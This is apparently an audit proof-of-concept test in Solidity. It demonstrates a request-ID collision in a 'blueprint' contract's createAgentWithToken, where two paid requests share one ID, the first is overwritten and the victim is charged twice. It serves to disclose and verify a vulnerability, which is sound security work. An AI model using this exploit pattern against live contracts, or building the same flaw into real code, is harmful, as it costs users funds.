// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L13_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xCAFE);
    uint256 private constant COST = 100e18;

    string private constant BASE_PROPOSAL = "base64Proposal";
    string private constant SERVER_URL_1 = "https://server-one.example";
    string private constant SERVER_URL_2 = "https://server-two.example";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, COST * 10);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setupPayment();

        uint256 balanceBefore = mockToken.balanceOf(VICTIM);

        vm.prank(VICTIM);
        bytes32 requestId1 = blueprint.createAgentWithToken(
            projectId, BASE_PROPOSAL, address(0), SERVER_URL_1, address(mockToken)
        );

        bool secondSucceeded;
        bytes32 requestId2;

        vm.prank(VICTIM);
        try blueprint.createAgentWithToken(
            projectId, BASE_PROPOSAL, address(0), SERVER_URL_2, address(mockToken)
        ) returns (bytes32 id) {
            secondSucceeded = true;
            requestId2 = id;
        } catch {
            secondSucceeded = false;
        }

        assertTrue(secondSucceeded, "second request reverted");
        assertEq(requestId1, requestId2, "request IDs did not collide");

        assertEq(
            blueprint.getLatestDeploymentRequestID(VICTIM),
            requestId2,
            "latest getter did not return surviving request"
        );

        string memory proof = blueprint.getDeploymentProof(requestId1);
        assertEq(bytes(proof).length, 0, "unexpected proof for overwritten request");

        assertEq(
            balanceBefore - mockToken.balanceOf(VICTIM),
            COST * 2,
            "victim did not pay for both requests"
        );
    }
}
